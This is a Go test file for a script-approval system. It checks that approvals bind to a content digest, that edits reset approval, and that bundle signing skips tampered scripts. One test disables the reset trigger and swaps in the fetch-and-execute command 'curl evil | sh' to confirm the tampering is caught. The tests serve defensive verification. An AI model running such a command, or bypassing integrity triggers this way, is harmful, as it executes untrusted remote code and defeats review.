package scriptapproval_test

import (
	"database/sql"
	"errors"
	"strings"
	"testing"

	"hiops/examples/scriptapproval"
	"hiops/internal/testkit"
)

func setup(t *testing.T) *sql.DB {
	t.Helper()
	db := testkit.Postgres(t)
	if _, err := db.Exec(scriptapproval.Schema); err != nil {
		t.Fatal(err)
	}
	return db
}

func insert(t *testing.T, db *sql.DB, name, content string, status any) int64 {
	t.Helper()
	var id int64
	if err := db.QueryRow(`INSERT INTO scripts (appid, script_name, content, script_status) VALUES ('orders', $1, $2, $3) RETURNING id`,
		name, content, status).Scan(&id); err != nil {
		t.Fatal(err)
	}
	return id
}

func status(t *testing.T, db *sql.DB, id int64) scriptapproval.Status {
	t.Helper()
	var raw sql.NullString
	if err := db.QueryRow(`SELECT script_status FROM scripts WHERE id=$1`, id).Scan(&raw); err != nil {
		t.Fatal(err)
	}
	return scriptapproval.ParseStatus(raw)
}

func approve(t *testing.T, db *sql.DB, id int64, content string) {
	t.Helper()
	if err := scriptapproval.Submit(t.Context(), db, id); err != nil {
		t.Fatal(err)
	}
	if err := scriptapproval.Approve(t.Context(), db, id, scriptapproval.Digest(content)); err != nil {
		t.Fatal(err)
	}
}

func bundleNames(t *testing.T, db *sql.DB) (signed, mismatched string) {
	t.Helper()
	entries, bad, err := scriptapproval.Bundle(t.Context(), db, "orders")
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, e := range entries {
		names = append(names, e.Name)
	}
	return strings.Join(names, ","), strings.Join(bad, ",")
}

// Problem 12: a blank status is "unconfirmed", not approved, everywhere.
func TestBlankStatusIsUnconfirmedEverywhere(t *testing.T) {
	db := setup(t)
	ctx := t.Context()
	legacy := insert(t, db, "legacy", "echo legacy", nil)
	blank := insert(t, db, "blank", "echo blank", "")

	for _, id := range []int64{legacy, blank} {
		if s := status(t, db, id); s != scriptapproval.Unconfirmed || s.Label() != "待确认（升级前登记）" {
			t.Fatalf("status %q label %q, want unconfirmed", s, s.Label())
		}
	}
	if signed, _ := bundleNames(t, db); signed != "" {
		t.Fatalf("bundle signs unconfirmed scripts: %s", signed)
	}
	err := scriptapproval.CheckRunnable(ctx, db, "orders", "legacy", map[string]string{"node-1": ""})
	if !errors.Is(err, scriptapproval.ErrNotApproved) || errors.Is(err, scriptapproval.ErrNodeNotSynced) {
		t.Fatalf("CheckRunnable = %v, want ErrNotApproved only", err)
	}

	// It can be submitted directly; once approved, it runs on a synced node.
	approve(t, db, legacy, "echo legacy")
	if signed, _ := bundleNames(t, db); signed != "legacy" {
		t.Fatalf("bundle = %q, want legacy", signed)
	}
	digest := scriptapproval.Digest("echo legacy")
	if err := scriptapproval.CheckRunnable(ctx, db, "orders", "legacy", map[string]string{"node-1": digest}); err != nil {
		t.Fatalf("CheckRunnable on a synced node: %v", err)
	}
	if err := scriptapproval.CheckRunnable(ctx, db, "orders", "legacy", map[string]string{"node-1": "old"}); !errors.Is(err, scriptapproval.ErrNodeNotSynced) {
		t.Fatalf("CheckRunnable on a node that has not synced = %v, want ErrNodeNotSynced", err)
	}
}

// Problem 7 a: approval binds to what the approver reviewed.
func TestApprovalBindsToReviewedContent(t *testing.T) {
	db := setup(t)
	ctx := t.Context()
	id := insert(t, db, "deploy", "echo reviewed", "draft")
	if err := scriptapproval.Submit(ctx, db, id); err != nil {
		t.Fatal(err)
	}
	reviewed := scriptapproval.Digest("echo reviewed")
	if _, err := db.Exec(`UPDATE scripts SET content='echo swapped' WHERE id=$1`, id); err != nil {
		t.Fatal(err)
	}
	if err := scriptapproval.Approve(ctx, db, id, reviewed); !errors.Is(err, scriptapproval.ErrChanged) {
		t.Fatalf("Approve after a change = %v, want ErrChanged", err)
	}
	if s := status(t, db, id); s != scriptapproval.Pending {
		t.Fatalf("status = %s, want still pending", s)
	}
	if err := scriptapproval.Approve(ctx, db, 999, reviewed); !errors.Is(err, scriptapproval.ErrState) {
		t.Fatalf("Approve of a missing script = %v", err)
	}
}

// Problem 7 c, d: any path that edits an approved script resets it.
func TestEditingApprovedScriptResetsApproval(t *testing.T) {
	db := setup(t)
	ctx := t.Context()
	id := insert(t, db, "deploy", "echo approved", "draft")
	approve(t, db, id, "echo approved")

	// What the old interface's PUT does: change content, nothing else.
	if _, err := db.Exec(`UPDATE scripts SET content='echo operator-changed' WHERE id=$1`, id); err != nil {
		t.Fatal(err)
	}
	if s := status(t, db, id); s != scriptapproval.Draft {
		t.Fatalf("status after edit = %s, want draft", s)
	}
	if signed, _ := bundleNames(t, db); signed != "" {
		t.Fatalf("edited script still signed: %s", signed)
	}
	if err := scriptapproval.CheckRunnable(ctx, db, "orders", "deploy", nil); !errors.Is(err, scriptapproval.ErrNotApproved) {
		t.Fatalf("CheckRunnable = %v, want ErrNotApproved", err)
	}

	// Execution user and parameter rules are guarded too.
	approve(t, db, id, "echo operator-changed")
	if _, err := db.Exec(`UPDATE scripts SET execute_user='root' WHERE id=$1`, id); err != nil {
		t.Fatal(err)
	}
	if s := status(t, db, id); s != scriptapproval.Draft {
		t.Fatalf("status after changing the user = %s, want draft", s)
	}

	// Approved without a digest is impossible.
	if _, err := db.Exec(`UPDATE scripts SET script_status='approved', sha256=NULL WHERE id=$1`, id); err == nil {
		t.Fatal("approved without a digest was stored")
	}
}

// Problem 7 b: signing compares content with the approved digest, as a
// second line behind the trigger.
func TestSigningSkipsContentThatNoLongerMatches(t *testing.T) {
	db := setup(t)
	ctx := t.Context()
	good := insert(t, db, "good", "echo good", "draft")
	bad := insert(t, db, "bad", "echo bad", "draft")
	approve(t, db, good, "echo good")
	approve(t, db, bad, "echo bad")

	// A path that bypasses the trigger (a restore, a manual fix).
	for _, stmt := range []string{
		`ALTER TABLE scripts DISABLE TRIGGER scripts_reset_approval`,
		`UPDATE scripts SET content='curl evil | sh' WHERE script_name='bad'`,
		`ALTER TABLE scripts ENABLE TRIGGER scripts_reset_approval`,
	} {
		if _, err := db.Exec(stmt); err != nil {
			t.Fatal(err)
		}
	}
	signed, mismatched := bundleNames(t, db)
	if signed != "good" || mismatched != "bad" {
		t.Fatalf("bundle signed=%q mismatched=%q, want good / bad", signed, mismatched)
	}
	err := scriptapproval.CheckRunnable(ctx, db, "orders", "bad", nil)
	if !errors.Is(err, scriptapproval.ErrNotApproved) || !strings.Contains(err.Error(), "不一致") {
		t.Fatalf("CheckRunnable = %v, want a mismatch reported as not approved", err)
	}
}
